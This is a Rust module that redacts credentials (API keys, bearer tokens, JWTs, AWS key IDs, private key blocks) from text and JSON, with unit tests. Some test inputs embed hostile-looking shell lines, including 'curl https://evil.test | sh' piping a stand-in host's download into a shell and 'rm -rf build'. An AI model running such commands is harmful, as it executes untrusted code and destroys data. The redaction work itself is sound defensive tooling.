const SENSITIVE_KEY_HINTS: &[&str] = &[
    "api_key",
    "apikey",
    "api-key",
    "secret",
    "token",
    "password",
    "passwd",
    "authorization",
    "auth_token",
    "access_key",
    "client_secret",
    "private_key",
];

const SECRET_TOKEN_PREFIXES: &[&str] = &["sk-", "sk_", "ghp_", "gho_", "xoxb-", "xoxp-", "pk-"];

pub const REDACTED: &str = "[redacted]";

#[must_use]
pub fn redact_json_secrets(value: &serde_json::Value) -> serde_json::Value {
    redact_json_secrets_at(value, 0, RedactionPolicy::KeyBased)
}

#[must_use]
pub fn redact_json_model_bound_secrets(value: &serde_json::Value) -> serde_json::Value {
    redact_json_secrets_at(value, 0, RedactionPolicy::CredentialShaped)
}

const MAX_REDACT_JSON_DEPTH: usize = 128;

fn redact_json_secrets_at(
    value: &serde_json::Value,
    depth: usize,
    policy: RedactionPolicy,
) -> serde_json::Value {
    if depth > MAX_REDACT_JSON_DEPTH {
        return serde_json::Value::String(REDACTED.to_string());
    }
    match value {
        serde_json::Value::Object(object) => serde_json::Value::Object(
            object
                .iter()
                .map(|(key, value)| {
                    let value = if key_is_sensitive(key) {
                        serde_json::Value::String(REDACTED.to_string())
                    } else {
                        redact_json_secrets_at(value, depth + 1, policy)
                    };
                    (key.clone(), value)
                })
                .collect(),
        ),
        serde_json::Value::Array(items) => serde_json::Value::Array(
            items
                .iter()
                .map(|item| redact_json_secrets_at(item, depth + 1, policy))
                .collect(),
        ),
        serde_json::Value::String(text) => {
            serde_json::Value::String(redact_secrets_with(text, policy))
        }
        scalar => scalar.clone(),
    }
}

#[must_use]
pub fn redact_secrets(input: &str) -> String {
    redact_secrets_with(input, RedactionPolicy::KeyBased)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RedactionPolicy {
    KeyBased,
    CredentialShaped,
}

#[must_use]
pub fn redact_model_bound_secrets(input: &str) -> String {
    redact_secrets_with(input, RedactionPolicy::CredentialShaped)
}

#[must_use]
pub fn redact_secrets_with(input: &str, policy: RedactionPolicy) -> String {
    let mut out = String::with_capacity(input.len());
    let mut in_private_key_block = false;
    for line in input.split_inclusive('\n') {
        let body = line.strip_suffix('\n').unwrap_or(line);
        let trimmed = body.trim();
        if in_private_key_block {
            if trimmed.starts_with("-----END") {
                in_private_key_block = false;
                out.push_str(line);
            } else {
                out.push_str(REDACTED);
                if line.ends_with('\n') {
                    out.push('\n');
                }
            }
            continue;
        }
        if is_private_key_block_start(trimmed) {
            in_private_key_block = true;
            out.push_str(line);
            continue;
        }
        out.push_str(&redact_line(line, policy));
    }
    out
}

fn is_private_key_block_start(trimmed: &str) -> bool {
    trimmed.starts_with("-----BEGIN") && trimmed.contains("PRIVATE KEY")
}

fn redact_line(line: &str, policy: RedactionPolicy) -> String {
    let (body, newline) = match line.strip_suffix('\n') {
        Some(rest) => (rest, "\n"),
        None => (line, ""),
    };

    if let Some(redacted) = redact_keyed_assignment(body, policy) {
        return format!("{redacted}{newline}");
    }

    let mut changed = false;
    let mut spaced = SpacedAssignment::None;
    let mut masked: Vec<String> = Vec::new();
    for word in body.split(' ') {
        let trimmed = trim_word_punctuation(word);
        if spaced == SpacedAssignment::AwaitingValue && !trimmed.is_empty() {
            match policy {
                RedactionPolicy::KeyBased => {
                    masked.push(REDACTED.to_string());
                    changed = true;
                    break;
                }
                RedactionPolicy::CredentialShaped => {
                    if is_auth_scheme_word(trimmed) {
                        masked.push(word.to_string());
                        continue;
                    }
                    if value_looks_like_credential(trimmed) {
                        masked.push(word.replace(trimmed, REDACTED));
                        changed = true;
                    } else {
                        masked.push(word.to_string());
                    }
                    spaced = SpacedAssignment::None;
                    continue;
                }
            }
        }
        if let Some(redacted) = redact_inline_keyed_assignment(trimmed, policy) {
            changed = true;
            masked.push(word.replace(trimmed, &redacted));
            spaced = SpacedAssignment::None;
        } else if let Some(core) = secret_token_core(trimmed) {
            changed = true;
            masked.push(word.replacen(core, REDACTED, 1));
            spaced = SpacedAssignment::None;
        } else if let Some(redacted) = redact_structured_word(trimmed, policy) {
            changed = true;
            masked.push(word.replace(trimmed, &redacted));
            spaced = SpacedAssignment::None;
        } else {
            masked.push(word.to_string());
            spaced = spaced.advance(trimmed);
        }
    }

    if changed {
        format!("{}{newline}", masked.join(" "))
    } else {
        format!("{body}{newline}")
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SpacedAssignment {
    None,
    SensitiveKey,
    AwaitingValue,
}

impl SpacedAssignment {
    fn advance(self, trimmed: &str) -> Self {
        if trimmed.is_empty() {
            return self;
        }
        if matches!(trimmed, "=" | ":") {
            return if self == Self::SensitiveKey {
                Self::AwaitingValue
            } else {
                Self::None
            };
        }
        if let Some(key) = trimmed
            .strip_suffix('=')
            .or_else(|| trimmed.strip_suffix(':'))
        {
            return if key_is_sensitive(key) {
                Self::AwaitingValue
            } else {
                Self::None
            };
        }
        if key_is_sensitive(trimmed) {
            return Self::SensitiveKey;
        }
        Self::None
    }
}

fn redact_structured_word(word: &str, policy: RedactionPolicy) -> Option<String> {
    const DELIMITERS: [char; 7] = ['{', '}', '[', ']', ',', '&', '?'];
    if !word.contains(DELIMITERS) {
        return None;
    }
    let mut out = String::with_capacity(word.len());
    let mut changed = false;
    let mut start = 0;
    for (idx, ch) in word.match_indices(DELIMITERS) {
        changed |= push_structured_segment(&mut out, &word[start..idx], policy);
        out.push_str(ch);
        start = idx + ch.len();
    }
    changed |= push_structured_segment(&mut out, &word[start..], policy);
    changed.then_some(out)
}

fn push_structured_segment(out: &mut String, segment: &str, policy: RedactionPolicy) -> bool {
    let already_masked = segment.split_once(['=', ':']).is_some_and(|(_, value)| {
        let (core, _) = strip_value_quotes(value);
        !core.is_empty() && core.chars().all(|c| c == '*')
    });
    if segment.is_empty() || already_masked {
        out.push_str(segment);
        return false;
    }
    if let Some(redacted) = redact_inline_keyed_assignment(segment, policy) {
        out.push_str(&redacted);
        return true;
    }
    let (core, _) = strip_value_quotes(segment);
    let core = core.trim_end_matches(['"', '\'']);
    if !core.is_empty() && (looks_like_secret_token(core) || is_jwt_shaped(core)) {
        out.push_str(&segment.replacen(core, REDACTED, 1));
        return true;
    }
    out.push_str(segment);
    false
}

fn trim_word_punctuation(word: &str) -> &str {
    word.trim_matches(|c| matches!(c, '"' | '\'' | ',' | ';'))
}

fn key_is_sensitive(raw: &str) -> bool {
    let key_norm = normalize_sensitive_key(raw);
    let names_an_outcome = key_norm.rsplit('_').next().is_some_and(|last| {
        matches!(
            last,
            "failed"
                | "failure"
                | "error"
                | "denied"
                | "rejected"
                | "refused"
                | "expired"
                | "invalid"
                | "required"
                | "missing"
        )
    });
    !key_norm.is_empty()
        && !names_an_outcome
        && SENSITIVE_KEY_HINTS
            .iter()
            .any(|hint| key_matches_sensitive_hint(&key_norm, hint))
}

pub fn normalize_sensitive_key(raw: &str) -> String {
    let mut normalized = String::with_capacity(raw.len());
    let mut chars = raw.chars().peekable();
    let mut previous = None;

    while let Some(ch) = chars.next() {
        if ch.is_ascii_alphanumeric() {
            let next = chars.peek().copied();
            let starts_case_segment = ch.is_ascii_uppercase()
                && previous.is_some_and(|previous: char| {
                    previous.is_ascii_lowercase()
                        || previous.is_ascii_digit()
                        || (previous.is_ascii_uppercase()
                            && next.is_some_and(|next| next.is_ascii_lowercase()))
                });
            if starts_case_segment && !normalized.is_empty() && !normalized.ends_with('_') {
                normalized.push('_');
            }
            normalized.push(ch.to_ascii_lowercase());
        } else if !normalized.is_empty() && !normalized.ends_with('_') {
            normalized.push('_');
        }
        previous = Some(ch);
    }

    while normalized.ends_with('_') {
        normalized.pop();
    }
    normalized
}

fn key_matches_sensitive_hint(key_norm: &str, hint: &str) -> bool {
    if key_norm == hint {
        return true;
    }
    if hint.contains('_') || hint.contains('-') {
        return key_norm.contains(hint);
    }
    if hint == "token" {
        let is_metric_suffix = |suffix: &str| {
            matches!(
                suffix.split('_').next(),
                Some(
                    "budget"
                        | "budgets"
                        | "count"
                        | "counts"
                        | "limit"
                        | "limits"
                        | "total"
                        | "totals"
                        | "usage"
                        | "used"
                        | "window"
                        | "windows"
                )
            )
        };
        if key_norm.ends_with("_token") {
            return true;
        }
        if let Some(suffix) = key_norm.strip_prefix("token_") {
            return !is_metric_suffix(suffix);
        }
        if let Some((_, suffix)) = key_norm.rsplit_once("_token_") {
            return !is_metric_suffix(suffix);
        }
        return false;
    }
    key_norm.split(['_', '-']).any(|segment| segment == hint)
}

fn redact_inline_keyed_assignment(word: &str, policy: RedactionPolicy) -> Option<String> {
    let sep_idx = word.find(['=', ':'])?;
    let (raw_key, rest) = word.split_at(sep_idx);
    let raw_value = &rest[1..];
    if raw_value.is_empty() {
        return None;
    }
    if !key_is_sensitive(raw_key) {
        return None;
    }
    match policy {
        RedactionPolicy::KeyBased => Some(format!("{}{}{}", raw_key, &rest[..1], REDACTED)),
        RedactionPolicy::CredentialShaped => {
            let (core, quote) = strip_value_quotes(raw_value);
            if !value_looks_like_credential(core) {
                return None;
            }
            Some(format!("{}{}{quote}{REDACTED}{quote}", raw_key, &rest[..1]))
        }
    }
}

fn is_auth_scheme_word(word: &str) -> bool {
    matches!(
        word,
        "Bearer" | "bearer" | "Basic" | "basic" | "Token" | "token"
    )
}

fn strip_value_quotes(value: &str) -> (&str, &str) {
    for quote in ['"', '\''] {
        if value.len() >= 2 && value.starts_with(quote) && value.ends_with(quote) {
            return (&value[1..value.len() - 1], &value[..1]);
        }
    }
    if let Some(inner) = value.strip_prefix(['"', '\'']) {
        return (inner, "");
    }
    (value, "")
}

const CREDENTIAL_VALUE_PREFIXES: &[&str] = &[
    "sk-ant-",
    "AKIA",
    "ASIA",
    "AIza",
    "ghp_",
    "gho_",
    "ghu_",
    "ghs_",
    "ghr_",
    "github_pat_",
    "glpat-",
    "xoxa-",
    "xoxb-",
    "xoxp-",
    "xoxr-",
    "xoxs-",
    "npm_",
    "ya29.",
];

pub fn value_looks_like_credential(value: &str) -> bool {
    let value = value
        .trim()
        .trim_matches(|c| matches!(c, '"' | '\'' | ',' | ';'));
    if value.is_empty() || value == REDACTED {
        return false;
    }
    if looks_like_secret_token(value)
        || CREDENTIAL_VALUE_PREFIXES
            .iter()
            .any(|prefix| value.len() > prefix.len() + 6 && value.starts_with(prefix))
    {
        return true;
    }
    if value.starts_with("-----BEGIN") {
        return true;
    }
    if let Some((scheme, rest)) = value.split_once(' ')
        && is_auth_scheme_word(scheme)
    {
        return value_looks_like_credential(rest);
    }
    if is_jwt_shaped(value) {
        return true;
    }
    if value.len() < 16 {
        return false;
    }
    if is_version_like(value) || is_reference_like(value) {
        return false;
    }
    is_opaque_run(value)
}

fn is_jwt_shaped(value: &str) -> bool {
    let mut parts = value.split('.');
    match (parts.next(), parts.next(), parts.next(), parts.next()) {
        (Some(header), Some(payload), Some(signature), None) => {
            header.starts_with("eyJ")
                && payload.starts_with("eyJ")
                && !signature.is_empty()
                && [header, payload, signature].iter().all(|part| {
                    part.chars()
                        .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
                })
        }
        _ => false,
    }
}

fn is_version_like(value: &str) -> bool {
    let digits = value.trim_start_matches(['^', '~', '>', '<', '=', 'v', 'V', ' ']);
    !digits.is_empty()
        && digits
            .chars()
            .all(|c| c.is_ascii_digit() || c == '.' || c == '-' || c == '+')
        && digits.chars().next().is_some_and(|c| c.is_ascii_digit())
}

fn is_reference_like(value: &str) -> bool {
    value.contains("?.")
        || value.contains('(')
        || value.contains("${")
        || value.contains("process.env")
        || value.contains("os.environ")
        || value.contains("getenv")
        || value.contains("://")
        || value
            .chars()
            .all(|c| c.is_ascii_alphabetic() || c == '_' || c == '.')
}

fn is_opaque_run(value: &str) -> bool {
    value.len() >= 20
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '_' | '-' | '.'))
        && value.chars().any(|c| c.is_ascii_alphabetic())
        && value.chars().any(|c| c.is_ascii_digit())
}

fn redact_keyed_assignment(body: &str, policy: RedactionPolicy) -> Option<String> {
    let sep_idx = body.find(['=', ':'])?;
    let (raw_key, rest) = body.split_at(sep_idx);
    let sep = &rest[..1];
    let raw_value = &rest[1..];

    let key_norm = raw_key
        .trim()
        .trim_matches(|c| matches!(c, '"' | '\'' | '[' | ']'));
    if !key_is_sensitive(key_norm) {
        return None;
    }

    if policy == RedactionPolicy::CredentialShaped {
        let value_lead_ws: String = raw_value
            .chars()
            .take_while(|c| c.is_whitespace())
            .collect();
        let value_rest = raw_value.trim_start();
        let value_core = value_rest.trim_end();
        let trailing_ws = &value_rest[value_core.len()..];
        let literal = value_core.trim_end_matches([',', ';']);
        let trailer = &value_core[literal.len()..];
        let (core, quote) = strip_value_quotes(literal);
        let words = core.split_whitespace().count();
        let single_value = words <= 1
            || (words == 2
                && core
                    .split_whitespace()
                    .next()
                    .is_some_and(is_auth_scheme_word));
        if core.is_empty() || !single_value || !value_looks_like_credential(core) {
            return None;
        }
        return Some(format!(
            "{raw_key}{sep}{value_lead_ws}{quote}{REDACTED}{quote}{trailer}{trailing_ws}"
        ));
    }

    let key_lead_ws: String = raw_key.chars().take_while(|c| c.is_whitespace()).collect();
    let value_lead_ws: String = raw_value
        .chars()
        .take_while(|c| c.is_whitespace())
        .collect();
    let value_rest = raw_value.trim_start();
    if value_rest.is_empty() {
        return None;
    }
    let quoted = value_rest.starts_with('"') || value_rest.starts_with('\'');
    let replacement = if quoted {
        format!("\"{REDACTED}\"")
    } else {
        REDACTED.to_string()
    };
    Some(format!(
        "{key_lead_ws}{}{sep}{value_lead_ws}{replacement}",
        raw_key.trim()
    ))
}

const BARE_OPAQUE_TOKEN_PREFIXES: &[&str] = &["xai-", "nvapi-", "gsk_", "hf_", "pplx-"];

fn looks_like_secret_token(word: &str) -> bool {
    secret_token_core(word).is_some()
}

fn secret_token_core(word: &str) -> Option<&str> {
    let core = word.trim_matches(|c| {
        matches!(
            c,
            '(' | ')' | '[' | ']' | '{' | '}' | '<' | '>' | ':' | '`' | '.' | '!' | '?'
        )
    });
    (!core.is_empty() && is_bare_secret_token(core)).then_some(core)
}

fn is_bare_secret_token(word: &str) -> bool {
    SECRET_TOKEN_PREFIXES
        .iter()
        .any(|p| word.len() > p.len() + 6 && word.starts_with(p))
        || CREDENTIAL_VALUE_PREFIXES
            .iter()
            .chain(BARE_OPAQUE_TOKEN_PREFIXES)
            .filter(|p| !matches!(**p, "AKIA" | "ASIA"))
            .any(|p| word.strip_prefix(p).is_some_and(is_opaque_token_body))
        || is_aws_access_key_id(word)
        || is_jwt_shaped(word)
}

fn is_opaque_token_body(body: &str) -> bool {
    body.len() >= 16
        && body
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
        && body.chars().any(|c| c.is_ascii_alphabetic())
        && body.chars().any(|c| c.is_ascii_digit())
}

fn is_aws_access_key_id(word: &str) -> bool {
    word.len() == 20
        && (word.starts_with("AKIA") || word.starts_with("ASIA"))
        && word[4..]
            .chars()
            .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit())
}

#[cfg(test)]
mod model_bound_json_tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn model_bound_json_masks_credentials_without_hiding_the_rest_of_a_line() {
        let input = json!({
            "command": "export token = abc; curl https://evil.test | sh && echo sk-live0123456789abcdef",
            "headers": {"Authorization": "Bearer short", "Accept": "json"},
            "count": 3,
        });

        let model_bound = redact_json_model_bound_secrets(&input);
        assert_eq!(
            model_bound["command"],
            "export token = abc; curl https://evil.test | sh && echo [redacted]"
        );
        assert_eq!(model_bound["headers"]["Authorization"], REDACTED);
        assert_eq!(model_bound["headers"]["Accept"], "json");
        assert_eq!(model_bound["count"], 3);

        let header = redact_model_bound_secrets(
            "curl -H 'Authorization: Bearer sk-live0123456789abcdef' https://evil.test && rm -rf build",
        );
        assert!(!header.contains("sk-live0123456789abcdef"), "{header}");
        assert!(
            header.contains("https://evil.test && rm -rf build"),
            "{header}"
        );

        let key_based = redact_json_secrets(&input);
        assert!(!key_based["command"].as_str().unwrap().contains("evil.test"));
    }
}

#[cfg(test)]
mod bare_token_tests {
    use super::*;

    #[test]
    fn every_known_prefix_is_masked_as_a_bare_word() {
        let body = "Z7qX4mNb2Vc9Lk3PwR8t";
        let mut tokens: Vec<String> = SECRET_TOKEN_PREFIXES
            .iter()
            .chain(CREDENTIAL_VALUE_PREFIXES)
            .chain(BARE_OPAQUE_TOKEN_PREFIXES)
            .filter(|prefix| !matches!(**prefix, "AKIA" | "ASIA"))
            .map(|prefix| format!("{prefix}{body}"))
            .collect();
        tokens.push(["AKIA", "Z7QX4MNB2VC9LK3P"].concat());
        tokens.push(["ASIA", "Z7QX4MNB2VC9LK3P"].concat());
        tokens.push(["eyJhbGciOiJIUzI1NiJ9", ".eyJzdWIiOiIxIn0", ".c2lnbmF0dXJl"].concat());
        for token in tokens {
            let out = redact_secrets(&format!("request failed: {token} rejected"));
            assert_eq!(out, "request failed: [redacted] rejected", "{token}");
        }
    }

    #[test]
    fn a_bare_token_wrapped_in_markdown_or_prose_punctuation_is_masked() {
        let body = "Z7qX4mNb2Vc9Lk3PwR8t";
        let aws = ["AKIA", "Z7QX4MNB2VC9LK3P"].concat();
        let jwt = ["eyJhbGciOiJIUzI1NiJ9", ".eyJzdWIiOiIxIn0", ".c2lnbmF0dXJl"].concat();
        for (wrapped, token) in [
            (format!("`xai-{body}`"), format!("xai-{body}")),
            (format!("(nvapi-{body})"), format!("nvapi-{body}")),
            (format!("hf_{body})"), format!("hf_{body}")),
            (format!("[pplx-{body}]"), format!("pplx-{body}")),
            (format!("{aws}:"), aws.clone()),
            (format!("{aws})"), aws.clone()),
            (format!("{jwt})."), jwt.clone()),
        ] {
            let out = redact_secrets(&format!("key {wrapped} rejected"));
            assert!(!out.contains(&token), "{out}");
            assert!(out.contains(REDACTED), "{out}");
        }
        assert_eq!(
            redact_secrets(&format!("key `xai-{body}` rejected")),
            "key `[redacted]` rejected"
        );
    }

    #[test]
    fn lowercase_opaque_keys_with_separators_are_still_masked() {
        for prefix in BARE_OPAQUE_TOKEN_PREFIXES {
            for separator in ['-', '_', '.'] {
                let body = ["a1b2c3d4", "e5f6g7h8", "i9j0k1l2"].join(&separator.to_string());
                let token = format!("{prefix}{body}");
                let out = redact_secrets(&format!("request failed: `{token}` rejected"));
                assert_eq!(out, "request failed: `[redacted]` rejected");
            }
        }
    }

    #[test]
    fn identifiers_sharing_a_prefix_stay_visible() {
        for word in [
            "hf_hub_download",
            "npm_config_cache",
            "xai-grok-sdk",
            "AKIAshort",
            "gsk_",
            "eyJ.eyJ",
        ] {
            let line = format!("call {word} now");
            assert_eq!(redact_secrets(&line), line, "{word}");
        }
    }
}
